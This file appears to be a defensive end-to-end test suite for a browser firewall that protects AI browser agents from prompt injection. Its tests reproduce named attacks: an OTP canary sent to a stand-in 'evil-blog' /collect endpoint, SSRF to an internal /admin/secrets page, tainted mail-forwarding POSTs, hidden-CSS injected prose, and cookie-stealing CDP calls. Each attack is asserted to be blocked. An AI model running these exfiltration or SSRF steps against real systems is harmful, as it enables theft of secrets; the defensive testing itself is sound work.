/**
 * @fileoverview Milestone 3 release Chromium end-to-end red-team, 5-SPA
 * usability, `browsesieve test`, `cli/` wrapper, Docker/Compose, and CI gate
 * verification suite.
 *
 * Drives real offline headless Chromium through the compiled
 * `target/release/browsesieve` binary against unmodified `fixtures/server.mjs`.
 */

import assert from 'node:assert/strict';
import { execFile, spawn } from 'node:child_process';
import fs from 'node:fs';
import http from 'node:http';
import { createRequire } from 'node:module';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';
import readline from 'node:readline';
import { after, before, beforeEach, describe, test } from 'node:test';
import { fileURLToPath } from 'node:url';
import { promisify } from 'node:util';

import {
  formatAuditRecord,
  parseCliArgs,
  resolveChromiumBin,
} from '../cli/lib/runner.mjs';
import {
  CANARY_OTP,
  CANARY_OTP_B64,
  STEALTH_FONTSIZE_MARKER,
  STEALTH_IFRAME_MARKER,
  STEALTH_OPACITY_MARKER,
  startFixtures,
} from '../fixtures/server.mjs';

const execFileAsync = promisify(execFile);
const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const REPO_ROOT = path.resolve(__dirname, '..');
const RELEASE_BIN = path.join(REPO_ROOT, 'target', 'release', 'browsesieve');
const CLI_BIN = path.join(REPO_ROOT, 'cli', 'bin', 'browsesieve.mjs');
const FALLBACK_PLAYWRIGHT_PATH = '/opt/browsesieve-deps/node_modules/playwright';

function loadPlaywright() {
  const req = createRequire(import.meta.url);
  try {
    return req('playwright');
  } catch (primaryErr) {
    try {
      return req(FALLBACK_PLAYWRIGHT_PATH);
    } catch (fallbackErr) {
      throw new Error(
        `Failed to load pre-installed playwright: ${primaryErr.message}; fallback: ${fallbackErr.message}`
      );
    }
  }
}

async function allocateEphemeralPorts(count) {
  const servers = [];
  try {
    for (let i = 0; i < count; i += 1) {
      const server = net.createServer();
      await new Promise((resolve, reject) => {
        server.once('error', reject);
        server.listen(0, '127.0.0.1', () => {
          server.removeListener('error', reject);
          resolve();
        });
      });
      servers.push(server);
    }
    return servers.map((s) => s.address().port);
  } finally {
    await Promise.all(
      servers.map((s) => new Promise((resolve) => s.close(() => resolve())))
    );
  }
}

function probeHttpJson(port, urlPath, timeoutMs = 1500) {
  return new Promise((resolve, reject) => {
    const req = http.get(
      { host: '127.0.0.1', port, path: urlPath, timeout: timeoutMs },
      (res) => {
        const chunks = [];
        res.on('data', (c) => chunks.push(c));
        res.on('end', () => {
          if (res.statusCode !== 200) {
            return reject(new Error(`HTTP ${res.statusCode} on 127.0.0.1:${port}${urlPath}`));
          }
          try {
            resolve(JSON.parse(Buffer.concat(chunks).toString('utf8')));
          } catch (err) {
            reject(err);
          }
        });
      }
    );
    req.on('timeout', () => req.destroy(new Error(`probe timeout on ${port}${urlPath}`)));
    req.on('error', reject);
  });
}

async function waitForDevToolsJson(port, timeoutMs = 15000) {
  const deadline = Date.now() + timeoutMs;
  let lastErr = null;
  while (Date.now() < deadline) {
    try {
      const info = await probeHttpJson(port, '/json/version', 1000);
      if (info && typeof info.webSocketDebuggerUrl === 'string') {
        return info;
      }
    } catch (err) {
      lastErr = err;
    }
    await new Promise((resolve) => setTimeout(resolve, 40));
  }
  throw new Error(
    `Timed out waiting for Chromium DevTools on 127.0.0.1:${port}/json/version: ${lastErr?.message || 'unknown'}`
  );
}

function sendRawProxyRequest(proxyPort, { method = 'GET', targetUrl, headers = {}, body = '' }) {
  return new Promise((resolve, reject) => {
    const req = http.request(
      { host: '127.0.0.1', port: proxyPort, method, path: targetUrl, headers },
      (res) => {
        const chunks = [];
        res.on('data', (c) => chunks.push(c));
        res.on('end', () => {
          const text = Buffer.concat(chunks).toString('utf8');
          let json = null;
          try {
            json = JSON.parse(text);
          } catch {
            // Non-JSON upstream or error body.
          }
          resolve({ status: res.statusCode, headers: res.headers, text, json });
        });
      }
    );
    req.on('error', reject);
    if (body) req.write(body);
    req.end();
  });
}

function assertPortClosed(port) {
  return new Promise((resolve, reject) => {
    const sock = net.connect({ host: '127.0.0.1', port });
    const timer = setTimeout(() => {
      sock.destroy();
      reject(new Error(`Timed out confirming port ${port} is closed`));
    }, 1500);
    sock.once('connect', () => {
      clearTimeout(timer);
      sock.destroy();
      reject(new Error(`Expected port ${port} to be closed after teardown, but it accepted a TCP connection`));
    });
    sock.once('error', (err) => {
      clearTimeout(timer);
      if (err.code === 'ECONNREFUSED' || err.code === 'ECONNRESET') {
        resolve();
      } else {
        reject(err);
      }
    });
  });
}

function terminateChild(proc, graceMs = 2000) {
  return new Promise((resolve) => {
    if (!proc || proc.exitCode !== null || proc.signalCode !== null) {
      return resolve();
    }
    let done = false;
    const finish = () => {
      if (done) return;
      done = true;
      clearTimeout(killTimer);
      resolve();
    };
    proc.once('exit', finish);
    proc.once('error', finish);
    try {
      proc.kill('SIGTERM');
    } catch {
      return finish();
    }
    const killTimer = setTimeout(() => {
      if (proc.exitCode === null && proc.signalCode === null) {
        try {
          proc.kill('SIGKILL');
        } catch {
          // ignore
        }
      }
      setTimeout(finish, 100).unref?.();
    }, graceMs);
    killTimer.unref?.();
  });
}

/**
 * Generates a Milestone 3 policy YAML pinning the 12 non-admin fixture
 * `host:port` pairs while intentionally omitting `internal-admin` from
 * `ssrf.allow_hosts`.
 */
function buildFixturePolicyYaml(manifest) {
  const allowedHosts = [
    manifest.trustedMail,
    manifest.evilBlog,
    manifest.githubApp,
    manifest.githubCdn,
    manifest.gmailApp,
    manifest.gmailStatic,
    manifest.jiraApp,
    manifest.atlassianSso,
    manifest.oauthClient,
    manifest.oauthIdp,
    manifest.hnApp,
    manifest.hnExternal,
  ].map((entry) => `    - "${entry.hostname}:${entry.port}"`);

  return [
    'version: 1',
    'ssrf:',
    '  block_private_ips: true',
    '  block_file_scheme: true',
    '  allow_hosts:',
    ...allowedHosts,
    'origins:',
    '  trusted_sensitive:',
    '    - "trusted-mail.test"',
    '    - "github.test"',
    '    - "mail-app.test"',
    '    - "jira-app.test"',
    '    - "id-sso.test"',
    '    - "oauth-idp.test"',
    '  trusted_public:',
    '    - "avatars-cdn.test"',
    '    - "mail-static.test"',
    '    - "oauth-client.test"',
    '    - "news-hn.test"',
    '  oauth_redirect_pairs:',
    '    - ["jira-app.test", "id-sso.test"]',
    '    - ["oauth-client.test", "oauth-idp.test"]',
    'taint:',
    '  on_tainted_cross_origin_write: deny',
    '  on_tainted_sensitive_nav: prompt',
    '  max_tainted_query_bytes: 512',
    '  seed_canaries:',
    `    - "${CANARY_OTP}"`,
    'cdp_gates:',
    '  block_methods:',
    '    - "Network.getAllCookies"',
    '    - "Storage.getCookies"',
    '    - "DOM.setFileInputFiles"',
    '  runtime_evaluate: audit',
    '  runtime_call_function_on: audit',
    '  add_script_on_new_document: audit',
    'dom_hygiene:',
    '  strip_unicode_control: true',
    '  hidden_css_mode: strip',
    '  min_hidden_prose_chars: 120',
    '',
  ].join('\n');
}

/**
 * Starts an isolated headless Chromium + compiled `target/release/browsesieve`
 * dual-chokepoint stack connected via Playwright `connectOverCDP()`.
 */
async function startReleaseStack(yamlPath) {
  const { chromium } = loadPlaywright();
  const [debugPort, egressPort, cdpPort] = await allocateEphemeralPorts(3);

  const launched = await chromium.launch({
    headless: true,
    args: [
      '--no-sandbox',
      '--disable-setuid-sandbox',
      '--disable-dev-shm-usage',
      '--disable-background-networking',
      `--remote-debugging-port=${debugPort}`,
      `--proxy-server=http://127.0.0.1:${egressPort}`,
      '--proxy-bypass-list=<-loopback>',
    ],
  });

  let proxyProc = null;
  let connected = null;
  const stdoutChunks = [];
  const stderrLines = [];
  const auditEvents = [];

  try {
    await waitForDevToolsJson(debugPort);

    proxyProc = spawn(
      RELEASE_BIN,
      [
        'run',
        '--config',
        yamlPath,
        '--egress-listen',
        `127.0.0.1:${egressPort}`,
        '--cdp-listen',
        `127.0.0.1:${cdpPort}`,
        '--upstream-cdp',
        `http://127.0.0.1:${debugPort}`,
        '--log-format',
        'jsonl',
        '--resolve',
        '*.test=127.0.0.1',
        '--resolve',
        '127.0.0.1.nip.io=127.0.0.1',
      ],
      { stdio: ['ignore', 'pipe', 'pipe'] }
    );

    proxyProc.stdout.on('data', (chunk) => stdoutChunks.push(chunk));

    await new Promise((resolve, reject) => {
      let settled = false;
      const timer = setTimeout(() => {
        if (!settled) {
          settled = true;
          reject(new Error(`Timed out waiting for browsesieve_ready:\n${stderrLines.join('\n')}`));
        }
      }, 10000);
      timer.unref?.();

      const rl = readline.createInterface({ input: proxyProc.stderr });
      proxyProc.once('exit', (code, signal) => {
        rl.close();
        if (!settled) {
          settled = true;
          clearTimeout(timer);
          reject(
            new Error(
              `browsesieve exited early (code=${code}, signal=${signal}):\n${stderrLines.join('\n')}`
            )
          );
        }
      });

      rl.on('line', (line) => {
        stderrLines.push(line);
        let parsed = null;
        try {
          parsed = JSON.parse(line);
        } catch {
          return;
        }
        if (parsed?.fields?.message === 'browsesieve_ready' && !settled) {
          settled = true;
          clearTimeout(timer);
          resolve();
        }
        if (
          parsed?.fields?.message === 'browsesieve_audit' ||
          parsed?.target === 'browsesieve::audit'
        ) {
          auditEvents.push(parsed.fields);
        }
      });
    });

    connected = await chromium.connectOverCDP(`http://127.0.0.1:${cdpPort}`);
    const context = connected.contexts()[0] || (await connected.newContext());

    return {
      launched,
      connected,
      context,
      egressPort,
      cdpPort,
      debugPort,
      auditEvents,
      stderrLines,
      getStdoutBuffer() {
        return Buffer.concat(stdoutChunks);
      },
      getBlockedEvents() {
        return auditEvents.filter((e) => e.action === 'block');
      },
      async close() {
        if (connected) await connected.close().catch(() => {});
        await terminateChild(proxyProc);
        await launched.close().catch(() => {});
      },
    };
  } catch (err) {
    if (connected) await connected.close().catch(() => {});
    await terminateChild(proxyProc);
    await launched.close().catch(() => {});
    throw err;
  }
}

function extractAxText(axResult) {
  return (axResult?.nodes || [])
    .map((n) => (n?.name && typeof n.name.value === 'string' ? n.name.value : ''))
    .filter(Boolean)
    .join('\n');
}

function extractDomSnapshotText(snapshot) {
  const strings = snapshot?.strings || [];
  const out = [];
  for (const doc of snapshot?.documents || []) {
    const nodeTypes = doc?.nodes?.nodeType || [];
    const nodeValues = doc?.nodes?.nodeValue || [];
    for (let i = 0; i < nodeValues.length; i += 1) {
      const si = nodeValues[i];
      if (typeof si === 'number' && si >= 0 && si < strings.length) {
        if (nodeTypes.length === 0 || nodeTypes[i] === 3) {
          const val = strings[si];
          if (val) out.push(val);
        }
      }
    }
  }
  return out.join('\n');
}

describe('Milestone 3 — Compiled Release Binary Chromium E2E, CLI Wrapper, Docker & CI Verification', () => {
  let fixtures;
  let tempDir;
  let policyYamlPath;

  before(async () => {
    assert.ok(
      fs.existsSync(RELEASE_BIN),
      `Compiled release binary missing at ${RELEASE_BIN}; run cargo build --release --offline first`
    );
    fixtures = await startFixtures();
    tempDir = fs.mkdtempSync(path.join(os.tmpdir(), 'browsesieve-m3-e2e-'));
    policyYamlPath = path.join(tempDir, 'browsesieve.m3.yaml');
    fs.writeFileSync(policyYamlPath, buildFixturePolicyYaml(fixtures.manifest), 'utf8');
  });

  beforeEach(() => {
    fixtures.resetTelemetry();
  });

  after(async () => {
    await fixtures?.stop();
    if (tempDir) {
      fs.rmSync(tempDir, { recursive: true, force: true });
    }
  });

  // Regression caught: Compiled target/release/browsesieve must block CometJacking
  // 302 Location, HTTP Refresh, and direct Base64 OTP canary exfiltration in real
  // headless Chromium with 0 evil-blog leaks, 0 stdout bytes, and zero secret logging.
  test('e2e_exploit_1_cometjacking_302_and_base64_exfil_blocked', async () => {
    const { trustedMail, evilBlog } = fixtures.manifest;
    const stack = await startReleaseStack(policyYamlPath);
    const page = await stack.context.newPage();

    try {
      const inboxRes = await page.goto(`${trustedMail.origin}/`, { waitUntil: 'load' });
      assert.equal(inboxRes.status(), 200);
      const otpText = await page.locator('#otp-message').textContent();
      assert.ok(otpText.includes(CANARY_OTP), 'trusted-mail fixture must display synthetic OTP canary');

      const redirRes = await page.goto(`${trustedMail.origin}/redirect-otp`);
      assert.equal(redirRes.status(), 403);
      assert.equal((await redirRes.json()).reason, 'canary_leak_redirect');

      const refreshRes = await page.goto(`${trustedMail.origin}/refresh-leak`);
      assert.equal(refreshRes.status(), 403);
      assert.equal((await refreshRes.json()).reason, 'canary_leak_redirect');

      const directRes = await page.goto(
        `${evilBlog.origin}/collect?q=${encodeURIComponent(CANARY_OTP_B64)}`
      );
      assert.equal(directRes.status(), 403);
      assert.equal((await directRes.json()).reason, 'canary_leak_egress');

      const telemetry = fixtures.getTelemetry();
      assert.equal(telemetry.evilBlog.collectHits, 0, 'evil-blog must receive 0 collect hits');
      assert.equal(telemetry.evilBlog.leaks.length, 0, 'evil-blog must record 0 leaked payloads');

      assert.equal(stack.getStdoutBuffer().length, 0, 'browsesieve run must emit 0 stdout bytes');
      const allLogs = stack.stderrLines.join('\n');
      assert.ok(!allLogs.includes(CANARY_OTP), 'audit logs must never leak raw CANARY_OTP');
      assert.ok(!allLogs.includes('MAIL_SECRET_COOKIE_01'), 'audit logs must never leak cookies');
    } finally {
      await stack.close();
    }
  });

  // Regression caught: Compiled target/release/browsesieve must block PleaseFix
  // DNS-rebinding SSRF (127.0.0.1.nip.io), direct loopback SSRF, userinfo URL spoofing,
  // tainted CDP sensitive-origin navigation, tainted Runtime.evaluate, and tainted
  // cross-origin POST mutations with 0 internal-admin hits and 0 mail actions.
  test('e2e_exploit_2_pleasefix_ssrf_userinfo_and_tainted_post_blocked', async () => {
    const { trustedMail, evilBlog, internalAdmin } = fixtures.manifest;
    const stack = await startReleaseStack(policyYamlPath);
    const page = await stack.context.newPage();

    try {
      const blogRes = await page.goto(`${evilBlog.origin}/article`, { waitUntil: 'load' });
      assert.equal(blogRes.status(), 200);

      // 1. DNS-rebinding SSRF via 127.0.0.1.nip.io in real Chromium -> 403 ssrf_private_ip.
      const nipRes = await page.goto(`http://127.0.0.1.nip.io:${internalAdmin.port}/admin/secrets`);
      assert.equal(nipRes.status(), 403);
      assert.equal((await nipRes.json()).reason, 'ssrf_private_ip');

      // 2. Direct loopback SSRF via --proxy-bypass-list=<-loopback> -> 403 ssrf_private_ip.
      const loopRes = await page.goto(`http://127.0.0.1:${internalAdmin.port}/admin/secrets`);
      assert.equal(loopRes.status(), 403);
      assert.equal((await loopRes.json()).reason, 'ssrf_private_ip');

      // 3. Userinfo URL spoofing (both via Chromium and direct wire request to egress proxy).
      // Keep status assertion outside try/catch so an unexpected HTTP 200 always fails (DEF-02).
      let uiRes = null;
      let uiNavErr = null;
      try {
        uiRes = await page.goto(
          `http://trusted-mail.test:pass@127.0.0.1:${internalAdmin.port}/admin/secrets`
        );
      } catch (err) {
        uiNavErr = err;
      }
      if (uiRes !== null) {
        assert.equal(
          uiRes.status(),
          403,
          `userinfo URL navigation must be denied with HTTP 403, got ${uiRes.status()}`
        );
      } else {
        assert.ok(uiNavErr instanceof Error, 'expected HTTP 403 or Chromium navigation error');
      }

      const rawUserinfo = await sendRawProxyRequest(stack.egressPort, {
        targetUrl: `http://trusted-mail.test:pass@127.0.0.1:${internalAdmin.port}/admin/secrets`,
        headers: { host: `127.0.0.1:${internalAdmin.port}` },
      });
      assert.equal(rawUserinfo.status, 403);
      assert.equal(rawUserinfo.json?.reason, 'userinfo_url_rejected');

      // 4. Tainted CDP pivot (Page.navigate to TrustedSensitive + Runtime.evaluate) fails closed.
      const cdp = await stack.context.newCDPSession(page);
      await assert.rejects(
        () => cdp.send('Page.navigate', { url: `${trustedMail.origin}/` }),
        /tainted_sensitive_nav|Blocked by browsesieve/i,
        'tainted CDP Page.navigate to TrustedSensitive origin must fail closed'
      );
      await assert.rejects(
        () => cdp.send('Runtime.evaluate', { expression: '1 + 1', returnByValue: true }),
        /tainted_script_eval|Blocked by browsesieve/i,
        'tainted CDP Runtime.evaluate must fail closed'
      );

      // 5. Tainted cross-origin egress POST to trusted-mail /action fails closed.
      const taintedPost = await sendRawProxyRequest(stack.egressPort, {
        method: 'POST',
        targetUrl: `${trustedMail.origin}/action`,
        headers: {
          host: `${trustedMail.hostname}:${trustedMail.port}`,
          'content-type': 'application/json',
        },
        body: JSON.stringify({ op: 'forward_all' }),
      });
      assert.equal(taintedPost.status, 403);
      assert.equal(taintedPost.json?.reason, 'tainted_cross_origin_write');

      const telemetry = fixtures.getTelemetry();
      assert.equal(telemetry.internalAdmin.hits, 0, 'internal-admin must receive 0 hits');
      assert.equal(telemetry.trustedMail.actions, 0, 'trusted-mail must receive 0 tainted POST actions');
    } finally {
      await stack.close();
    }
  });

  // Regression caught: Compiled target/release/browsesieve must strip >120-char
  // opacity:0, font-size:0, and opacity:0 <iframe> payloads plus covert Unicode from
  // DOMSnapshot + AXTree while preserving legitimate visible prose and WCAG .sr-only
  // labels, and block all 3 Playwright-profile CDP escape methods.
  test('e2e_exploit_3_webprompttrap_hidden_css_iframe_unicode_and_cdp_escapes_blocked', async () => {
    const { evilBlog } = fixtures.manifest;
    const stack = await startReleaseStack(policyYamlPath);
    const page = await stack.context.newPage();

    try {
      const res = await page.goto(`${evilBlog.origin}/article`, { waitUntil: 'load' });
      assert.equal(res.status(), 200);

      const cdp = await stack.context.newCDPSession(page);
      const snapshot = await cdp.send('DOMSnapshot.captureSnapshot', {
        computedStyles: ['opacity', 'font-size', 'visibility'],
      });
      const axTree = await cdp.send('Accessibility.getFullAXTree');

      assert.ok(
        Array.isArray(snapshot.documents) && snapshot.documents.length >= 2,
        'DOMSnapshot must include main document and child stealth iframe document'
      );

      const snapText = extractDomSnapshotText(snapshot);
      const axText = extractAxText(axTree);

      assert.ok(!axText.includes(STEALTH_OPACITY_MARKER), 'opacity:0 prose must be stripped from AXTree');
      assert.ok(!snapText.includes(STEALTH_OPACITY_MARKER), 'opacity:0 prose must be stripped from DOMSnapshot');
      assert.ok(!axText.includes(STEALTH_FONTSIZE_MARKER), 'font-size:0 prose must be stripped from AXTree');
      assert.ok(!snapText.includes(STEALTH_FONTSIZE_MARKER), 'font-size:0 prose must be stripped from DOMSnapshot');
      assert.ok(!axText.includes(STEALTH_IFRAME_MARKER), 'opacity:0 iframe prose must be stripped from AXTree');
      assert.ok(!snapText.includes(STEALTH_IFRAME_MARKER), 'opacity:0 iframe prose must be stripped from DOMSnapshot');
      assert.ok(
        !/[\u{E0000}-\u{E007F}\u202E\u200B]/u.test(axText),
        'covert Unicode tags, bidi RLO, and ZWSP must be stripped from AXTree'
      );

      // Visible prose and WCAG .sr-only labels must remain intact.
      assert.ok(
        axText.includes('Normal visible heading with clean summary text.'),
        'cleaned heading text must be preserved after Unicode stripping'
      );
      assert.ok(axText.includes('Quarterly release notes'), 'visible article prose must be preserved');
      assert.ok(axText.includes('Close modal dialog'), 'sr-only Close button label must be preserved');
      assert.ok(axText.includes('Open navigation menu'), 'sr-only Menu button label must be preserved');
      assert.ok(axText.includes('Skip to main content'), 'sr-only Skip link must be preserved');

      // All 3 Playwright-profile CDP escape methods must be deterministically blocked.
      for (const method of [
        'Network.getAllCookies',
        'Storage.getCookies',
        'DOM.setFileInputFiles',
      ]) {
        await assert.rejects(
          () => cdp.send(method),
          /Blocked by browsesieve CDP policy/,
          `CDP escape method ${method} must be blocked`
        );
      }
    } finally {
      await stack.close();
    }
  });

  // Regression caught: SPA Workflow 1 (GitHub PR + cross-origin CDN avatar/script +
  // visible 16px child inside font-size:0 wrapper + WCAG .sr-only/aria-live) must
  // pass through compiled browsesieve with 0 blocks and 0 false DOM strips.
  test('e2e_spa_workflow_1_github_pr_cdn_and_visible_16px_child_pass', async () => {
    const { githubApp } = fixtures.manifest;
    const stack = await startReleaseStack(policyYamlPath);
    const page = await stack.context.newPage();

    try {
      const res = await page.goto(`${githubApp.origin}/org/repo/pull/42`, { waitUntil: 'load' });
      assert.equal(res.status(), 200);

      await page.waitForFunction(
        () => document.body.dataset.avatarLoaded === 'true' && document.body.dataset.cdnScript === 'ready'
      );
      const title = await page.locator('#pr-title').textContent();
      assert.ok(title.includes('enforce deterministic egress checks'));

      const cdp = await stack.context.newCDPSession(page);
      await cdp.send('DOMSnapshot.captureSnapshot', {
        computedStyles: ['opacity', 'font-size', 'visibility'],
      });
      const axText = extractAxText(await cdp.send('Accessibility.getFullAXTree'));

      assert.ok(axText.includes('Copy branch name'), 'sr-only button must not be stripped');
      assert.ok(
        axText.includes('All 4 CI checks passed for pull request #42'),
        'concise aria-live status must not be stripped'
      );
      assert.ok(
        axText.includes('Review summary: this pull request enforces post-DNS SSRF blocking'),
        'visible font-size:16px child inside font-size:0 wrapper must not be falsely stripped'
      );

      const telemetry = fixtures.getTelemetry();
      assert.ok(telemetry.spa.githubCdn >= 2, 'CDN must serve avatar SVG and PR script');
      assert.equal(stack.getBlockedEvents().length, 0, 'Workflow 1 must have 0 proxy blocks');
    } finally {
      await stack.close();
    }
  });

  // Regression caught: SPA Workflow 2 (Gmail inbox + cross-origin static CSS/SVG/JS +
  // untainted same-origin POST /api/archive) must pass with 0 blocks and 0 false strips.
  test('e2e_spa_workflow_2_gmail_inbox_static_assets_and_same_origin_post_pass', async () => {
    const { gmailApp } = fixtures.manifest;
    const stack = await startReleaseStack(policyYamlPath);
    const page = await stack.context.newPage();

    try {
      const res = await page.goto(`${gmailApp.origin}/inbox`, { waitUntil: 'load' });
      assert.equal(res.status(), 200);

      await page.waitForFunction(
        () => document.body.dataset.logoLoaded === 'true' && document.body.dataset.staticJs === 'loaded'
      );

      const archive = await page.evaluate(async () => {
        const r = await fetch('/api/archive', {
          method: 'POST',
          body: JSON.stringify({ id: 'thread-1' }),
        });
        return { status: r.status, body: await r.json() };
      });
      assert.equal(archive.status, 200);
      assert.deepEqual(archive.body, { archived: true });

      const cdp = await stack.context.newCDPSession(page);
      await cdp.send('DOMSnapshot.captureSnapshot', {
        computedStyles: ['opacity', 'font-size', 'visibility'],
      });
      const axText = extractAxText(await cdp.send('Accessibility.getFullAXTree'));
      assert.ok(axText.includes('Primary Inbox'), 'visible inbox heading must be preserved');
      assert.ok(axText.includes('Archive conversation'), 'sr-only archive button must be preserved');

      const telemetry = fixtures.getTelemetry();
      assert.ok(telemetry.spa.gmailStatic >= 3, 'static host must serve CSS, SVG, and JS');
      assert.equal(stack.getBlockedEvents().length, 0, 'Workflow 2 must have 0 proxy blocks');
    } finally {
      await stack.close();
    }
  });

  // Regression caught: SPA Workflow 3 (Jira + Atlassian SSO multi-hop 302 redirect pair
  // with session cookie handoff) must pass cleanly with 0 blocks and 0 false strips.
  test('e2e_spa_workflow_3_jira_and_atlassian_sso_302_redirect_pass', async () => {
    const { jiraApp } = fixtures.manifest;
    const stack = await startReleaseStack(policyYamlPath);
    const page = await stack.context.newPage();

    try {
      const res = await page.goto(`${jiraApp.origin}/projects/BS`, { waitUntil: 'load' });
      assert.equal(res.status(), 200);
      assert.equal(page.url(), `${jiraApp.origin}/projects/BS`);

      const boardTitle = await page.locator('#board-title').textContent();
      assert.equal(boardTitle, 'BrowseSieve Sprint Board');

      const cdp = await stack.context.newCDPSession(page);
      await cdp.send('DOMSnapshot.captureSnapshot', {
        computedStyles: ['opacity', 'font-size', 'visibility'],
      });
      const axText = extractAxText(await cdp.send('Accessibility.getFullAXTree'));
      assert.ok(axText.includes('BrowseSieve Sprint Board'));
      assert.ok(axText.includes('Create new issue'));

      const telemetry = fixtures.getTelemetry();
      assert.ok(telemetry.spa.atlassianSso >= 1, 'Atlassian SSO endpoint must complete 302 hop');
      assert.equal(stack.getBlockedEvents().length, 0, 'Workflow 3 must have 0 proxy blocks');
    } finally {
      await stack.close();
    }
  });

  // Regression caught: SPA Workflow 4 (OAuth 2.0 Authorization Code 302 redirect flow
  // across oauth-client.test <-> oauth-idp.test) must pass with 0 blocks.
  test('e2e_spa_workflow_4_oauth2_authorization_code_flow_pass', async () => {
    const { oauthClient, oauthIdp } = fixtures.manifest;
    const stack = await startReleaseStack(policyYamlPath);
    const page = await stack.context.newPage();

    try {
      await page.goto(`${oauthClient.origin}/login`, { waitUntil: 'load' });
      await Promise.all([
        page.waitForURL((u) => u.origin === oauthIdp.origin),
        page.click('#oauth-start'),
      ]);
      await Promise.all([
        page.waitForURL((u) => u.origin === oauthClient.origin && u.pathname === '/auth/callback'),
        page.click('#approve-oauth'),
      ]);

      const text = await page.locator('#oauth-success').textContent();
      assert.equal(text, 'OAuth Connected (code=AUTH-CODE-999)');

      const telemetry = fixtures.getTelemetry();
      assert.ok(telemetry.spa.oauthIdp >= 2, 'OAuth IdP must handle authorize and approve hops');
      assert.equal(stack.getBlockedEvents().length, 0, 'Workflow 4 must have 0 proxy blocks');
    } finally {
      await stack.close();
    }
  });

  // Regression caught: SPA Workflow 5 (Hacker News outbound read-only link to
  // UntrustedExternal docs-ext.test) must load with 0 blocks and expose #ext-article
  // cleanly via Accessibility.getFullAXTree while tainted Runtime.evaluate fails closed.
  test('e2e_spa_workflow_5_hacker_news_outbound_link_axtree_and_tainted_eval_blocked', async () => {
    const { hnApp, hnExternal } = fixtures.manifest;
    const stack = await startReleaseStack(policyYamlPath);
    const page = await stack.context.newPage();

    try {
      const hnRes = await page.goto(`${hnApp.origin}/`, { waitUntil: 'load' });
      assert.equal(hnRes.status(), 200);

      await Promise.all([
        page.waitForURL((u) => u.origin === hnExternal.origin, { waitUntil: 'load' }),
        page.click('#outbound-story'),
      ]);

      // Read #ext-article via Accessibility.getFullAXTree (safe on tainted sessions).
      const cdp = await stack.context.newCDPSession(page);
      await cdp.send('DOMSnapshot.captureSnapshot', {
        computedStyles: ['opacity', 'font-size', 'visibility'],
      });
      const axText = extractAxText(await cdp.send('Accessibility.getFullAXTree'));
      assert.ok(
        axText.includes('Deterministic Browser Firewalls'),
        'article heading on docs-ext.test must appear in AXTree'
      );
      assert.ok(
        axText.includes('Clean public technical article content.'),
        'article body on docs-ext.test must appear in AXTree without false stripping'
      );

      const telemetry = fixtures.getTelemetry();
      assert.ok(telemetry.spa.hnExternal >= 1, 'docs-ext.test must serve outbound article');
      assert.equal(
        stack.getBlockedEvents().length,
        0,
        'read-only HN outbound workflow must have 0 proxy blocks before script eval test'
      );

      // Verify tainted Runtime.evaluate fails closed now that docs-ext.test tainted the session.
      await assert.rejects(
        () => cdp.send('Runtime.evaluate', { expression: 'document.title', returnByValue: true }),
        /tainted_script_eval|Blocked by browsesieve/i,
        'Runtime.evaluate on tainted docs-ext.test session must fail closed'
      );
    } finally {
      await stack.close();
    }
  });

  // Regression caught: Compiled browsesieve CDP proxy never injects Fetch.enable, so
  // Playwright page.route() coexists cleanly without collision on untainted sessions.
  test('e2e_playwright_page_route_fetch_enable_coexistence', async () => {
    const { trustedMail } = fixtures.manifest;
    const stack = await startReleaseStack(policyYamlPath);
    const page = await stack.context.newPage();

    try {
      let routeHits = 0;
      await page.route('**/api/otp', (route) => {
        routeHits += 1;
        return route.fulfill({
          status: 200,
          contentType: 'application/json',
          body: JSON.stringify({ intercepted: true }),
        });
      });

      await page.goto(`${trustedMail.origin}/`, { waitUntil: 'load' });
      const fetched = await page.evaluate(async () => (await fetch('/api/otp')).json());
      assert.equal(routeHits, 1, 'Playwright page.route() handler must fire cleanly');
      assert.deepEqual(fetched, { intercepted: true });

      const cdp = await stack.context.newCDPSession(page);
      const axText = extractAxText(await cdp.send('Accessibility.getFullAXTree'));
      assert.ok(axText.includes('Trusted Mail'));
      assert.equal(stack.getBlockedEvents().length, 0);
    } finally {
      await stack.close();
    }
  });

  // Regression caught (INV-09): Compiled target/release/browsesieve must stay strictly
  // under 20 MB and `browsesieve test --json` must exit 0 proving 3/3 deterministic blocks.
  test('release_binary_self_test_json_3_of_3_and_size_under_20mb', async () => {
    const stat = fs.statSync(RELEASE_BIN);
    const maxBytes = 20 * 1024 * 1024;
    assert.ok(stat.size > 0, 'release binary must be non-empty');
    assert.ok(
      stat.size < maxBytes,
      `release binary size ${stat.size} bytes exceeds 20 MB budget (${maxBytes} bytes)`
    );

    const { stdout, stderr } = await execFileAsync(RELEASE_BIN, ['test', '--json']);
    const report = JSON.parse(stdout);
    assert.equal(report.passed, 3, `expected 3 passed cases, stderr=${stderr}`);
    assert.equal(report.total, 3);
    assert.equal(report.cases.length, 3);
    const ids = report.cases.map((c) => c.id).sort();
    assert.deepEqual(ids, ['cometjacking', 'pleasefix', 'webprompttrap']);
    for (const c of report.cases) {
      assert.equal(c.passed, true, `case ${c.id} failed: ${JSON.stringify(c)}`);
    }

    const plain = await execFileAsync(RELEASE_BIN, ['test']);
    assert.ok(plain.stdout.includes('3/3 exploits deterministically blocked'));
  });

  // Regression caught (INV-08): cli/bin/browsesieve.mjs wrapper must inject
  // --cdp-endpoint and env vars, keep stdout 100% pure for JSON-RPC child frames,
  // stream audit blocks exclusively to stderr, enforce --proxy-bypass-list=<-loopback>
  // SSRF protection (0 admin hits), and tear down Chromium + browsesieve cleanly.
  test('cli_wrapper_stdout_purity_cdp_endpoint_injection_ssrf_block_and_teardown', async () => {
    const { internalAdmin } = fixtures.manifest;
    const fakeAgentPath = path.join(tempDir, 'fake_mcp_agent.mjs');

    const fakeAgentSource = `
import { createRequire } from 'node:module';

const req = createRequire(import.meta.url);
let playwright;
try {
  playwright = req('playwright');
} catch {
  playwright = req(${JSON.stringify(FALLBACK_PLAYWRIGHT_PATH)});
}

const argv = process.argv.slice(2);
const epIdx = argv.indexOf('--cdp-endpoint');
const cdpEndpoint = epIdx !== -1 ? argv[epIdx + 1] : null;
if (!cdpEndpoint) {
  process.stderr.write('missing --cdp-endpoint arg\\n');
  process.exit(11);
}
if (process.env.BROWSESIEVE_CDP_ENDPOINT !== cdpEndpoint) {
  process.stderr.write('BROWSESIEVE_CDP_ENDPOINT mismatch\\n');
  process.exit(12);
}
const egressProxy = process.env.BROWSESIEVE_EGRESS_PROXY;
